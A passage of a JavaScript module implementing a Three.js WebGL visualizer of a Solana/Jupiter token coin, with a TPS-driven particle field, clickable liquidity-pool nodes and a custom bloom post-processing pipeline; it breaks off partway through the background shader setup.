import { createRequire } from 'module';

const require = createRequire(import.meta.url);

/**
 * ============================================================================
 *  SOLANA × JUPITER DEX — Standalone Three.js 3D WebGL Visualizer
 * ============================================================================
 *
 *  A dependency-light, self-contained WebGL module that renders:
 *
 *    1. A glowing, rotatable 3D Solana token coin with physically based
 *       metallic reflections (procedural PMREM studio environment, bevelled
 *       lathe body, extruded emissive Solana mark, etched face plate).
 *    2. A floating orbital particle field whose density, velocity and
 *       brightness are driven by the live TPS figure (2 800 TPS default),
 *       rendered with a custom additive point shader.
 *    3. Interactive 3D liquidity-pool nodes for Whirlpool, Meteora and
 *       Phoenix — hoverable, clickable, with animated energy conduits back
 *       to the coin and DOM labels.
 *    4. A custom HDR bloom + ACES tone-mapping + vignette post pipeline
 *       (no EffectComposer / addon dependency).
 *
 *  Usage (ES module):
 *    import { createSolanaVisualizer } from './solana-jupiter-3d.js';
 *    const viz = await createSolanaVisualizer(document.querySelector('canvas'), {
 *      tps: 2800,
 *      onPoolSelect: (pool) => console.log(pool.name, pool.tvl),
 *    });
 *
 *  Usage (script tag) — the module self-registers on `window`:
 *    <script type="module" src="solana-jupiter-3d.js"></script>
 *    <script type="module">
 *      await window.SolanaJupiterVisualizer.mount(document.querySelector('canvas'));
 *    </script>
 *
 *  Three.js is resolved automatically, in order:
 *    1. `window.THREE`                      (already on the page)
 *    2. bare `import('three')`              (import map / bundler)
 *    3. `./vendor/three.module.js`          (vendored offline copy)
 *    4. jsDelivr CDN                        (always-available fallback)
 *
 *  Note: the canvas should be sized by CSS (e.g. `width:100%;height:100%`);
 *  the module matches its backing store to the device pixel ratio.
 *
 *  @license MIT
 * ============================================================================
 */

/* -------------------------------------------------------------------------- *
 *  Palette & defaults
 * -------------------------------------------------------------------------- */

const PALETTE = {
  solanaPurple: 0x9945ff,
  solanaGreen: 0x14f195,
  jupAmber: 0xf5a623,
  jupLime: 0xc7f284,
  chrome: 0xbcc3d8,
};

const DEFAULT_POOLS = [
  {
    id: 'whirlpool',
    name: 'Whirlpool',
    protocol: 'ORCA · CONCENTRATED LIQUIDITY',
    tvl: '$48.2M',
    volume24h: '$212.4M',
    fees: '0.30%',
    color: '#9945FF',
    position: { theta: 0.42, phi: 1.02, radius: 3.05 },
  },
  {
    id: 'meteora',
    name: 'Meteora',
    protocol: 'DLMM · DYNAMIC LIQUIDITY',
    tvl: '$76.5M',
    volume24h: '$318.9M',
    fees: '0.25%',
    color: '#14F195',
    position: { theta: 2.38, phi: 1.72, radius: 3.3 },
  },
  {
    id: 'phoenix',
    name: 'Phoenix',
    protocol: 'DYNAMIC AMM · PASSIVE VAULTS',
    tvl: '$21.7M',
    volume24h: '$96.1M',
    fees: '0.25%',
    color: '#F5A623',
    position: { theta: 4.32, phi: 1.34, radius: 3.1 },
  },
];

const DEFAULTS = {
  /* data ------------------------------------------------------------------ */
  tps: 2800,
  pools: DEFAULT_POOLS,

  /* geometry -------------------------------------------------------------- */
  coinRadius: 1.34,
  coinThickness: 0.28,
  particleCount: 5200,
  particleRadius: [1.95, 4.75],

  /* look & feel ----------------------------------------------------------- */
  bloom: { strength: 0.75, wide: 0.5, threshold: 0.85, soft: 0.45 },
  exposure: 1.02,
  vignette: 0.62,
  background: 0x04050b,
  transparent: false,
  showGrid: true,
  showLabels: true,
  showConnections: true,
  autoFocusOnSelect: false,

  /* camera ---------------------------------------------------------------- */
  camera: {
    fov: 42,
    near: 0.1,
    far: 120,
    position: [0.35, 0.85, 6.35],
    minDistance: 3.4,
    maxDistance: 13,
    minPolar: 0.18,
    maxPolar: Math.PI - 0.18,
  },

  /* interaction ----------------------------------------------------------- */
  autoRotate: true,
  autoRotateSpeed: 0.19,
  damping: 0.085,
  zoomSpeed: 0.9,
  rotateSpeed: 0.0042,

  /* misc ------------------------------------------------------------------ */
  hud: true,
  pixelRatio: null, // null = auto (min(devicePixelRatio, 2))
  quality: 'high', // 'low' | 'medium' | 'high'
  onPoolSelect: null,
  debug: false,
};

/* -------------------------------------------------------------------------- *
 *  Three.js resolution
 * -------------------------------------------------------------------------- */

const CDN_THREE = 'https://cdn.jsdelivr.net/npm/three@0.160.0/build/three.module.js';

function hasImportMap() {
  return (
    typeof document !== 'undefined' &&
    !!document.querySelector('script[type="importmap"], script[type="importmap"]')
  );
}

async function loadThree() {
  /* 1 — already present on the page ------------------------------------- */
  if (typeof window !== 'undefined' && window.THREE && window.THREE.WebGLRenderer) {
    return window.THREE;
  }

  const attempts = [];

  /* 2 — bare specifier (import map / bundler) ---------------------------- */
  if (hasImportMap()) {
    attempts.push(() => import('three'));
  }

  /* 3 — vendored offline copy sitting next to this module ---------------- */
  try {
    const vendored = new URL('./vendor/three.module.js', import.meta.url).href;
    attempts.push(() => import(/* @vite-ignore */ vendored));
  } catch (_) {
    /* import.meta unavailable — fall through to the CDN */
  }

  /* 4 — CDN fallback ------------------------------------------------------ */
  attempts.push(() => import(/* @vite-ignore */ CDN_THREE));

  let lastError = null;
  for (const attempt of attempts) {
    try {
      const mod = await attempt();
      const THREE = mod && mod.WebGLRenderer ? mod : mod && mod.default;
      if (THREE && THREE.WebGLRenderer) return THREE;
    } catch (err) {
      lastError = err;
    }
  }
  throw new Error(
    '[Solana3D] Unable to load Three.js. Provide window.THREE, an import map ' +
      'entry for "three", or a vendored copy at ./vendor/three.module.js. ' +
      `Last error: ${lastError && lastError.message}`
  );
}

/* -------------------------------------------------------------------------- *
 *  The official Solana mark, traced from the 24x24 viewBox path
 *  (SVG y grows downwards, so index 0 is the bottom bar).
 * -------------------------------------------------------------------------- */

const SOLANA_BARS = [
  { yTop: 18.0313, yBot: 22.1706, tl: 4.4248, tr: 23.8764, bl: 0.117, br: 19.9144 },
  { yTop: 9.6958, yBot: 13.8351, tl: 4.4248, tr: 23.8764, bl: 0.4599, br: 19.9144 },
  { yTop: 2.3725, yBot: 6.7225, tl: 4.7596, tr: 23.54, bl: 0.46, br: 19.2415 },
];
const SOLANA_CX = 12;
const SOLANA_CY = 12.2716;
const SOLANA_SPAN_Y = 19.798;

/** Draw the Solana mark flat into a 2D context (used by the reverse face). */
function drawSolanaMarkFlat(ctx, cx, cy, height, colorTop = '#14F195', colorBottom = '#9945FF') {
  const scale = height / SOLANA_SPAN_Y;
  const g = ctx.createLinearGradient(0, cy - height / 2, 0, cy + height / 2);
  g.addColorStop(0, colorTop);
  g.addColorStop(0.55, '#2FB6C8');
  g.addColorStop(1, colorBottom);
  ctx.fillStyle = g;

  SOLANA_BARS.forEach((bar) => {
    const p = (x, y) => [cx + (x - SOLANA_CX) * scale, cy - (y - SOLANA_CY) * scale];
    ctx.beginPath();
    ctx.moveTo(...p(bar.tl, bar.yTop));
    ctx.lineTo(...p(bar.tr, bar.yTop));
    ctx.lineTo(...p(bar.br, bar.yBot));
    ctx.lineTo(...p(bar.bl, bar.yBot));
    ctx.closePath();
    ctx.fill();
  });
}

/* -------------------------------------------------------------------------- *
 *  Small DOM helpers
 * -------------------------------------------------------------------------- */

function makeEl(tag, className, text) {
  const node = document.createElement(tag);
  if (className) node.className = className;
  if (text != null) node.textContent = text;
  return node;
}

function roundRect(ctx, x, y, w, h, r) {
  if (typeof ctx.roundRect === 'function') {
    ctx.beginPath();
    ctx.roundRect(x, y, w, h, r);
    return;
  }
  const rad = Math.min(r, w / 2, h / 2);
  ctx.beginPath();
  ctx.moveTo(x + rad, y);
  ctx.arcTo(x + w, y, x + w, y + h, rad);
  ctx.arcTo(x + w, y + h, x, y + h, rad);
  ctx.arcTo(x, y + h, x, y, rad);
  ctx.arcTo(x, y, x + w, y, rad);
  ctx.closePath();
}

/* -------------------------------------------------------------------------- *
 *  Procedural textures
 * -------------------------------------------------------------------------- */

function canvas2d(size, height) {
  const c = document.createElement('canvas');
  c.width = size;
  c.height = height || size;
  return { canvas: c, ctx: c.getContext('2d') };
}

/** Circular-brushed roughness map for the coin body (u = circumference). */
function brushedRoughnessTexture(THREE, size = 1024) {
  const { canvas, ctx } = canvas2d(size, 512);
  ctx.fillStyle = '#4a4a4a';
  ctx.fillRect(0, 0, size, 512);

  // Horizontal streaks => concentric brushing once mapped onto the lathe.
  for (let i = 0; i < 2600; i += 1) {
    const y = Math.random() * 512;
    const h = 0.4 + Math.random() * 1.6;
    const v = 40 + Math.random() * 120;
    ctx.fillStyle = `rgba(${v},${v},${v},${0.06 + Math.random() * 0.2})`;
    ctx.fillRect(0, y, size, h);
  }

  // A few brighter "polish" bands.
  for (let i = 0; i < 26; i += 1) {
    const y = Math.random() * 512;
    const v = 150 + Math.random() * 90;
    ctx.fillStyle = `rgba(${v},${v},${v},0.22)`;
    ctx.fillRect(0, y, size, 1 + Math.random() * 2);
  }

  // Milled reeding on the rim (the middle band of the lathe profile).
  const rimTop = 512 * 0.4;
  const rimBottom = 512 * 0.6;
  for (let i = 0; i < 160; i += 1) {
    const x = (i / 160) * size + (i % 2 ? 1.4 : 0);
    const v = 90 + Math.random() * 70;
    ctx.fillStyle = `rgba(${v},${v},${v},0.4)`;
    ctx.fillRect(x, rimTop, 2.0, rimBottom - rimTop);
  }
  // Soften the transition into the reeding.
  const fade = ctx.createLinearGradient(0, rimTop - 26, 0, rimTop + 10);
  fade.addColorStop(0, 'rgba(74,74,74,1)');
  fade.addColorStop(1, 'rgba(74,74,74,0)');
  ctx.fillStyle = fade;
  ctx.fillRect(0, rimTop - 26, size, 36);
  const fade2 = ctx.createLinearGradient(0, rimBottom - 10, 0, rimBottom + 26);
  fade2.addColorStop(0, 'rgba(74,74,74,0)');
  fade2.addColorStop(1, 'rgba(74,74,74,1)');
  ctx.fillStyle = fade2;
  ctx.fillRect(0, rimBottom - 10, size, 36);

  const tex = new THREE.CanvasTexture(canvas);
  tex.wrapS = THREE.RepeatWrapping;
  tex.wrapT = THREE.RepeatWrapping;
  tex.repeat.set(1, 1);
  tex.anisotropy = 8;
  return tex;
}

/** Dark anodised face plate: rings, tick marks and engraved typography. */
function coinFaceTexture(THREE, size = 1024) {
  const { canvas, ctx } = canvas2d(size);
  const c = size / 2;

  // Base plate — radial anodised gradient.
  const base = ctx.createRadialGradient(c * 0.78, c * 0.68, size * 0.04, c, c, c);
  base.addColorStop(0, '#454d78');
  base.addColorStop(0.35, '#232a45');
  base.addColorStop(0.72, '#111629');
  base.addColorStop(1, '#080b14');
  ctx.fillStyle = base;
  ctx.beginPath();
  ctx.arc(c, c, c, 0, Math.PI * 2);
  ctx.fill();

  // Fine concentric guilloche lines.
  ctx.lineWidth = 1;
  for (let r = size * 0.12; r < size * 0.49; r += 5) {
    ctx.strokeStyle = `rgba(150,170,255,${0.028 + Math.random() * 0.035})`;
    ctx.beginPath();
    ctx.arc(c, c, r, 0, Math.PI * 2);
    ctx.stroke();
  }

  // Rings.
  const ring = (radius, width, color) => {
    ctx.strokeStyle = color;
    ctx.lineWidth = width;
    ctx.beginPath();
    ctx.arc(c, c, radius, 0, Math.PI * 2);
    ctx.stroke();
  };
  ring(size * 0.478, 6, 'rgba(153,69,255,0.55)');
  ring(size * 0.462, 2, 'rgba(20,241,149,0.42)');
  ring(size * 0.41, 2, 'rgba(190,205,255,0.16)');
  ring(size * 0.3, 1.5, 'rgba(190,205,255,0.09)');

  // Tick marks around the bezel.
  for (let i = 0; i < 96; i += 1) {
    const a = (i / 96) * Math.PI * 2;
    const major = i % 8 === 0;
    const r0 = size * (major ? 0.425 : 0.438);
    const r1 = size * 0.456;
    ctx.strokeStyle = major ? 'rgba(199,242,132,0.5)' : 'rgba(160,175,220,0.2)';
    ctx.lineWidth = major ? 2.5 : 1.2;
    ctx.beginPath();
    ctx.moveTo(c + Math.cos(a) * r0, c + Math.sin(a) * r0);
    ctx.lineTo(c + Math.cos(a) * r1, c + Math.sin(a) * r1);
    ctx.stroke();
  }

  // Engraved typography.
  const setFont = (px, weight, spacing = 0) => {
    ctx.font = `${weight} ${px}px "Helvetica Neue", Helvetica, Arial, sans-serif`;
    try {
      ctx.letterSpacing = `${spacing}px`;
    } catch (_) {
      /* older engines simply ignore letter spacing */
    }
  };
  ctx.textAlign = 'center';
  ctx.textBaseline = 'middle';

  setFont(42, 700, 14);
  ctx.fillStyle = 'rgba(232,239,255,0.92)';
  ctx.fillText('JUPITER', c, c - size * 0.315);
  setFont(21, 500, 9);
  ctx.fillStyle = 'rgba(20,241,149,0.8)';
  ctx.fillText('SOLANA DEX', c, c + size * 0.3);
  setFont(17, 500, 7);
  ctx.fillStyle = 'rgba(199,242,132,0.58)';
  ctx.fillText('2 800 TPS · MAINNET', c, c + size * 0.355);

  const tex = new THREE.CanvasTexture(canvas);
  tex.colorSpace = THREE.SRGBColorSpace;
  tex.anisotropy = 8;
  return tex;
}

/** Reverse face plate: a milled network globe with the flat Solana mark. */
function coinBackTexture(THREE, size = 1024) {
  const { canvas, ctx } = canvas2d(size);
  const c = size / 2;

  const base = ctx.createRadialGradient(c * 0.3, c * 0.26, size * 0.02, c, c, c);
  base.addColorStop(0, '#232a45');
  base.addColorStop(0.45, '#12162a');
  base.addColorStop(1, '#05070e');
  ctx.fillStyle = base;
  ctx.beginPath();
  ctx.arc(c, c, c, 0, Math.PI * 2);
  ctx.fill();

  // Globe wireframe — latitude rings and longitude arcs.
  ctx.save();
  ctx.beginPath();
  ctx.arc(c, c, size * 0.36, 0, Math.PI * 2);
  ctx.clip();

  ctx.lineWidth = 1.4;
  for (let i = 1; i < 9; i += 1) {
    const t = i / 9;
    const ry = Math.abs(size * 0.36 * Math.cos(Math.PI * t));
    const y = c - size * 0.36 + size * 0.72 * t;
    ctx.strokeStyle = `rgba(153,69,255,${0.1 + 0.1 * Math.sin(t * Math.PI)})`;
    ctx.beginPath();
    ctx.ellipse(c, y, size * 0.36, ry, 0, 0, Math.PI * 2);
    ctx.stroke();
  }
  for (let i = 0; i < 7; i += 1) {
    const rx = size * 0.36 * Math.abs(Math.cos((i / 7) * Math.PI));
    ctx.strokeStyle = `rgba(20,241,149,0.12)`;
    ctx.beginPath();
    ctx.ellipse(c, c, rx, size * 0.36, 0, 0, Math.PI * 2);
    ctx.stroke();
  }

  // Node dots on the wireframe.
  for (let i = 0; i < 46; i += 1) {
    const a = Math.random() * Math.PI * 2;
    const r = Math.sqrt(Math.random()) * size * 0.355;
    const x = c + Math.cos(a) * r;
    const y = c + Math.sin(a) * r;
    const s = 1.5 + Math.random() * 3;
    ctx.fillStyle = Math.random() > 0.5 ? 'rgba(20,241,149,0.7)' : 'rgba(153,69,255,0.7)';
    ctx.beginPath();
    ctx.arc(x, y, s, 0, Math.PI * 2);
    ctx.fill();
  }
  ctx.restore();

  // Flat Solana mark in the centre.
  drawSolanaMarkFlat(ctx, c, c - size * 0.01, size * 0.2);

  // Rings.
  const ring = (radius, width, color) => {
    ctx.strokeStyle = color;
    ctx.lineWidth = width;
    ctx.beginPath();
    ctx.arc(c, c, radius, 0, Math.PI * 2);
    ctx.stroke();
  };
  ring(size * 0.478, 6, 'rgba(20,241,149,0.4)');
  ring(size * 0.462, 2, 'rgba(153,69,255,0.5)');

  ctx.textAlign = 'center';
  ctx.textBaseline = 'middle';
  ctx.font = '600 24px "Helvetica Neue", Helvetica, Arial, sans-serif';
  try {
    ctx.letterSpacing = '8px';
  } catch (_) {
    /* ignore */
  }
  ctx.fillStyle = 'rgba(199,242,132,0.62)';
  ctx.fillText('SOLANA', c, c + size * 0.3);
  ctx.font = '500 17px "Helvetica Neue", Helvetica, Arial, sans-serif';
  ctx.fillStyle = 'rgba(234,240,255,0.34)';
  ctx.fillText('JUPITER AGGREGATOR', c, c + size * 0.345);

  const tex = new THREE.CanvasTexture(canvas);
  tex.colorSpace = THREE.SRGBColorSpace;
  tex.anisotropy = 8;
  return tex;
}

/** Soft radial sprite used for halos and node glows. */
function glowSpriteTexture(THREE, size = 256) {
  const { canvas, ctx } = canvas2d(size);
  const c = size / 2;
  const g = ctx.createRadialGradient(c, c, 0, c, c, c);
  g.addColorStop(0, 'rgba(255,255,255,1)');
  g.addColorStop(0.12, 'rgba(255,255,255,0.72)');
  g.addColorStop(0.32, 'rgba(255,255,255,0.2)');
  g.addColorStop(0.62, 'rgba(255,255,255,0.045)');
  g.addColorStop(1, 'rgba(255,255,255,0)');
  ctx.fillStyle = g;
  ctx.fillRect(0, 0, size, size);
  const tex = new THREE.CanvasTexture(canvas);
  tex.colorSpace = THREE.SRGBColorSpace;
  return tex;
}

/** Pool node label plate (name + TVL). */
function labelTexture(THREE, pool, size = 512) {
  const h = 160;
  const { canvas, ctx } = canvas2d(size, h);

  const pad = 6;
  roundRect(ctx, pad, pad, size - pad * 2, h - pad * 2, 26);
  ctx.fillStyle = 'rgba(8,10,18,0.85)';
  ctx.fill();
  ctx.strokeStyle = `${pool.color}88`;
  ctx.lineWidth = 2;
  ctx.stroke();

  // Accent bar.
  roundRect(ctx, pad + 14, 34, 6, h - 68, 3);
  ctx.fillStyle = pool.color;
  ctx.fill();

  ctx.textAlign = 'left';
  ctx.textBaseline = 'middle';
  ctx.font = '700 46px "Helvetica Neue", Helvetica, Arial, sans-serif';
  ctx.fillStyle = '#f4f7ff';
  ctx.fillText(pool.name, pad + 34, 62);

  ctx.font = '500 30px "Helvetica Neue", Helvetica, Arial, sans-serif';
  ctx.fillStyle = `${pool.color}dd`;
  ctx.fillText(`TVL ${pool.tvl}`, pad + 34, 108);

  const tex = new THREE.CanvasTexture(canvas);
  tex.colorSpace = THREE.SRGBColorSpace;
  tex.anisotropy = 8;
  return tex;
}

/** Vertical brand gradient (green -> teal -> cyan -> purple) for the Solana mark. */
function markGradientTexture(THREE, size = 8) {
  const { canvas, ctx } = canvas2d(size, 256);
  const g = ctx.createLinearGradient(0, 0, 0, 256);
  g.addColorStop(0, '#14F195'); // v = 1 (top of the mark)
  g.addColorStop(0.62, '#31D0A0');
  g.addColorStop(0.34, '#2FB6C8');
  g.addColorStop(1, '#9945FF'); // v = 0 (bottom of the mark)
  ctx.fillStyle = g;
  ctx.fillRect(0, 0, size, 256);
  const tex = new THREE.CanvasTexture(canvas);
  tex.colorSpace = THREE.SRGBColorSpace;
  tex.wrapS = THREE.ClampToEdgeWrapping;
  tex.wrapT = THREE.ClampToEdgeWrapping;
  return tex;
}

/* -------------------------------------------------------------------------- *
 *  Shared GLSL
 * -------------------------------------------------------------------------- */

const QUAD_VERT = /* glsl */ `
  varying vec2 vUv;
  void main() {
    vUv = uv;
    gl_Position = vec4(position.xy, 0.0, 1.0);
  }
`;

/* -------------------------------------------------------------------------- *
 *  Main class
 * -------------------------------------------------------------------------- */

/**
 * Standalone Jupiter × Solana 3D network visualizer.
 * @class SolanaJupiterVisualizer
 */
export class SolanaJupiterVisualizer {
  constructor(options = {}) {
    this.options = this._mergeOptions(DEFAULTS, options);
    this.THREE = null;
    this.canvas = null;
    this.renderer = null;
    this.scene = null;
    this.camera = null;

    this._mounted = false;
    this._disposed = false;
    this._readyPromise = null;
    this._listeners = new Map();

    this._tps = this.options.tps;
    this._autoRotate = this.options.autoRotate;
    this._hovered = null;
    this._selected = null;
    this._time = 0;
    this._lastFrame = 0;
    this._rafId = null;
    this._frames = 0;
    this._fpsClock = 0;
    this._fps = 0;
    this._focusActive = false;
    this._focusTarget = null;

    this._poolNodes = [];
    this._hitTargets = [];
    this._disposables = [];
    this._pointers = new Map();
    this._dragState = null;

    this.stats = { fps: 0, tps: this._tps, drawCalls: 0, triangles: 0, pools: 0 };
  }

  /* ------------------------------------------------------------------ *
   *  Lifecycle
   * ------------------------------------------------------------------ */

  /**
   * Mount the visualizer onto a canvas element.
   * @param {HTMLCanvasElement} canvas
   * @param {object} [options]
   * @returns {Promise<SolanaJupiterVisualizer>}
   */
  async mount(canvas, options = {}) {
    if (this._readyPromise) return this._readyPromise;
    if (!canvas || typeof canvas.getContext !== 'function') {
      throw new Error('[Solana3D] `mount()` requires a <canvas> element.');
    }

    this._readyPromise = this._init(canvas, options).catch((err) => {
      this._readyPromise = null;
      throw err;
    });
    return this._readyPromise;
  }

  /** Promise that resolves once the scene has been created. */
  get ready() {
    return this._readyPromise || Promise.resolve(this);
  }

  async _init(canvas, options) {
    this.options = this._mergeOptions(this.options, options);
    const THREE = await loadThree();
    this.THREE = THREE;
    this.canvas = canvas;

    /* -- scratch vectors (avoid per-frame allocation) ------------------- */
    this._v1 = new THREE.Vector3();
    this._v2 = new THREE.Vector3();
    this._v3 = new THREE.Vector3();

    /* -- renderer ------------------------------------------------------ */
    this.renderer = new THREE.WebGLRenderer({
      canvas,
      antialias: false, // MSAA is handled by the offscreen render target
      alpha: !!this.options.transparent,
      powerPreference: 'high-performance',
      preserveDrawingBuffer: false,
    });
    this.renderer.setClearColor(this.options.background, this.options.transparent ? 0 : 1);
    this.renderer.toneMapping = THREE.NoToneMapping; // ACES is applied in the composite pass
    this.renderer.outputColorSpace = THREE.SRGBColorSpace;
    this.renderer.info.autoReset = false;

    this._enableFloatTargets();

    this._maxPixelRatio = this._resolvePixelRatio();
    this.renderer.setPixelRatio(this._maxPixelRatio);

    /* -- scene / camera ------------------------------------------------ */
    this.scene = new THREE.Scene();

    const cam = this.options.camera;
    this.camera = new THREE.PerspectiveCamera(cam.fov, 1, cam.near, cam.far);
    this.camera.position.set(cam.position[0], cam.position[1], cam.position[2]);

    this._target = new THREE.Vector3(0, 0, 0);
    this._spherical = new THREE.Spherical();
    this._sphericalTarget = new THREE.Spherical();
    this._offset = new THREE.Vector3();
    this.camera.position.sub(this._target);
    this._spherical.setFromVector3(this.camera.position);
    this._sphericalTarget.copy(this._spherical);
    this._defaultSpherical = this._spherical.clone();
    this._defaultRadius = this._spherical.radius;

    /* -- content ------------------------------------------------------- */
    this._buildEnvironment();
    this._buildBackground();
    this._buildLights();
    this._buildCoin();
    this._buildGrid();
    this._buildParticles();
    this._buildPoolNodes();
    this._buildPostProcessing();

    /* -- interaction --------------------------------------------------- */
    this._bindEvents();
    this._resize();
    if (this.options.hud) this._buildHud();

    this._mounted = true;
    this._loop = this._loop.bind(this);
    this._rafId = requestAnimationFrame(this._loop);

    this.emit('ready', this);
    return this;
  }

  /** Tear everything down and restore the DOM to its original shape. */
  dispose() {
    if (this._disposed) return;
    this._disposed = true;
    this._mounted = false;

    if (this._rafId) cancelAnimationFrame(this._rafId);
    this._rafId = null;

    this._unbindEvents();
    this._destroyHud();

    this._poolNodes.forEach((node) => this._removePoolNode(node));
    this._poolNodes.length = 0;
    this._hitTargets.length = 0;

    this._disposables.forEach((d) => {
      try {
        if (d && typeof d.dispose === 'function') d.dispose();
      } catch (_) {
        /* ignore */
      }
    });
    this._disposables.length = 0;

    [this._sceneRT, this._brightRT, this._blurA, this._blurB, this._wideA, this._wideB].forEach(
      (rt) => rt && rt.dispose()
    );

    if (this._envRT) {
      this._envRT.dispose();
      this._envRT = null;
    }
    if (this._pmrem) {
      this._pmrem.dispose();
      this._pmrem = null;
    }
    if (this.renderer) {
      this.renderer.dispose();
      this.renderer.forceContextLoss();
      this.renderer = null;
    }
    this.emit('dispose', this);
    this._listeners.clear();
  }

  /* ------------------------------------------------------------------ *
   *  Public API
   * ------------------------------------------------------------------ */

  /** Register an event handler. Events: ready | pool:hover | pool:select | tick | dispose */
  on(event, handler) {
    if (typeof handler !== 'function') return this;
    if (!this._listeners.has(event)) this._listeners.set(event, new Set());
    this._listeners.get(event).add(handler);
    return this;
  }

  /** Remove an event handler. */
  off(event, handler) {
    const set = this._listeners.get(event);
    if (set) set.delete(handler);
    return this;
  }

  /** Emit an event. */
  emit(event, payload) {
    const set = this._listeners.get(event);
    if (!set) return;
    set.forEach((fn) => {
      try {
        fn(payload, this);
      } catch (err) {
        console.error(`[Solana3D] listener for "${event}" threw:`, err);
      }
    });
  }

  /** Update the simulated throughput (drives the orbital particle field). */
  setTPS(tps) {
    const value = Math.max(0, Number(tps) || 0);
    this._tps = value;
    this.stats.tps = value;

    const normalised = Math.min(1.6, value / 2800);
    if (this._particleMaterial) {
      this._particleMaterial.uniforms.uTps.value = normalised;
    }
    if (this._particleGeometry) {
      const total = this.options.particleCount;
      const active = Math.max(320, Math.round(total * Math.min(1, normalised * 0.62 + 0.12)));
      this._particleGeometry.setDrawRange(0, Math.min(total, active));
    }
    this._updateHudTps(value);
    return this;
  }

  /** Enable / disable the idle camera orbit. */
  setAutoRotate(enabled) {
    this._autoRotate = !!enabled;
    return this;
  }

  /** Adjust the bloom in real time. */
  setBloom({ strength, wide, threshold } = {}) {
    const b = this.options.bloom;
    if (strength != null) b.strength = strength;
    if (wide != null) b.wide = wide;
    if (threshold != null) b.threshold = threshold;
    if (this._compositeMaterial) {
      this._compositeMaterial.uniforms.uStrength.value = b.strength;
      this._compositeMaterial.uniforms.uWide.value = b.wide;
    }
    if (this._brightMaterial) {
      this._brightMaterial.uniforms.uThreshold.value = b.threshold;
    }
    return this;
  }

  /** Show / hide the DOM overlay. */
  setHudVisible(visible) {
    if (this._hudOverlay) this._hudOverlay.style.display = visible ? '' : 'none';
    return this;
  }

  /** Toggle the pool label sprites. */
  setLabelsVisible(visible) {
    this.options.showLabels = !!visible;
    this._poolNodes.forEach((node) => {
      if (node.label) node.label.visible = this.options.showLabels;
    });
    return this;
  }

  /** Highlight a pool node programmatically. */
  setPoolHighlight(id) {
    this._poolNodes.forEach((node) => {
      node.active = node.data.id === id;
    });
    return this;
  }

  /** Select a pool node programmatically (fires the same events as a click). */
  selectPool(id) {
    const node = this._poolNodes.find((n) => n.data.id === id);
    if (node) this._selectNode(node);
    return this;
  }

  /** Smoothly move the camera towards a pool node. */
  focusPool(id) {
    const node = this._poolNodes.find((n) => n.data.id === id);
    if (!node) return this;
    this._focusTarget = node.group.position.clone();
    this._focusActive = true;
    this._sphericalTarget.radius = this._clampRadius(3.1);
    return this;
  }

  /** Reset the camera to its default framing. */
  resetView() {
    this._sphericalTarget.theta = this._defaultSpherical.theta;
    this._sphericalTarget.phi = this._defaultSpherical.phi;
    this._sphericalTarget.radius = this._defaultRadius;
    this._focusActive = false;
    this._target.set(0, 0, 0);
    return this;
  }

  /** Change the rendering quality tier. */
  setQuality(tier = 'high') {
    const map = { low: 0.75, medium: 1.25, high: 2 };
    this.options.quality = tier;
    this._maxPixelRatio = Math.min(this._devicePixelRatio(), map[tier] ?? 2);
    this.renderer.setPixelRatio(this._maxPixelRatio);
    this._resize();
    return this;
  }

  /** Grab the current frame as a PNG data URL. */
  capture(type = 'image/png') {
    if (!this.renderer || !this.canvas) return null;
    this._renderFrame();
    return this.canvas.toDataURL(type);
  }

  /** Force a resize pass (useful after layout changes). */
  resize() {
    this._resize();
    return this;
  }

  /* ------------------------------------------------------------------ *
   *  Scene construction
   * ------------------------------------------------------------------ */

  _enableFloatTargets() {
    this._floatTargets = false;
    try {
      const gl = this.renderer.getContext();
      const full = gl.getExtension('EXT_color_buffer_float');
      const half = gl.getExtension('EXT_color_buffer_half_float');
      const linear = gl.getExtension('OES_texture_float_linear');
      this._floatTargets = !!(full || half);
      this._floatLinear = !!(linear || full);
    } catch (_) {
      this._floatTargets = false;
    }
  }

  _buildEnvironment() {
    const THREE = this.THREE;
    const pmrem = new THREE.PMREMGenerator(this.renderer);
    pmrem.compileEquirectangularShader();
    this._pmrem = pmrem;

    const envScene = new THREE.Scene();

    // Gradient dome — dark space with a purple horizon and a green underglow.
    const dome = new THREE.Mesh(
      new THREE.SphereGeometry(40, 32, 24),
      new THREE.ShaderMaterial({
        side: THREE.BackSide,
        depthWrite: false,
        uniforms: {
          uTop: { value: new THREE.Color(0x2a2f55) },
          uHorizon: { value: new THREE.Color(0x1a0b33) },
          uBottom: { value: new THREE.Color(0x03110c) },
        },
        vertexShader: /* glsl */ `
          varying vec3 vDir;
          void main() {
            vDir = normalize(position);
            gl_Position = projectionMatrix * modelViewMatrix * vec4(position, 1.0);
          }
        `,
        fragmentShader: /* glsl */ `
          uniform vec3 uTop; uniform vec3 uHorizon; uniform vec3 uBottom;
          varying vec3 vDir;
          void main() {
            float h = vDir.y * 0.5 + 0.5;
            vec3 col = mix(uBottom, uHorizon, smoothstep(0.0, 0.52, h));
            col = mix(col, uTop, smoothstep(0.5, 1.0, h));
            gl_FragColor = vec4(col, 1.0);
          }
        `,
      })
    );
    envScene.add(dome);

    // Studio light cards — these are what you actually see in the metal.
    const card = (color, intensity, pos, scale) => {
      const mesh = new THREE.Mesh(
        new THREE.PlaneGeometry(1, 1),
        new THREE.MeshBasicMaterial({
          color: new THREE.Color(color).multiplyScalar(intensity),
          side: THREE.DoubleSide,
        })
      );
      mesh.position.set(pos[0], pos[1], pos[2]);
      mesh.scale.set(scale[0], scale[1], 1);
      mesh.lookAt(0, 0, 0);
      envScene.add(mesh);
    };

    card(0xffffff, 3.2, [0, 8, 5], [16, 9]); // key light
    card(0x9945ff, 2.0, [-9, 2.5, -3], [12, 10]); // purple rim
    card(0x14f195, 1.6, [9, -1.5, -2], [11, 9]); // green rim
    card(0xbfd4ff, 1.1, [0, -7, 2], [14, 7]); // bounce
    card(0xffffff, 2.1, [-2, 1, 10], [5, 12]); // specular streak

    const rt = pmrem.fromScene(envScene, 0.035, 0.1, 100);
    this._envRT = rt;
    this.scene.environment = rt.texture;

    envScene.traverse((o) => {
      if (o.isMesh) {
        o.geometry.dispose();
        o.material.dispose();
      }
    });
  }

  _buildBackground() {
    const THREE = this.THREE;
    if (this.options.transparent) return;

    const mesh = new THREE.Mesh(
      new THREE.SphereGeometry(55, 48, 32),
      new THREE.ShaderMaterial({
        side: THREE.BackSide,
        depthWrite: false,
        uniforms: {
          uColorTop: { value: new THREE.Color(0x0a0d1c) },
          uColorBottom: { value: new THREE.Color(0x03040a) },
          uGlow: { value: new THREE.Color(0x2a1152) },
        },
        vertexShader: /* glsl */ `
          varying vec3 vDir;
          void main() {
            vDir = normalize(position);
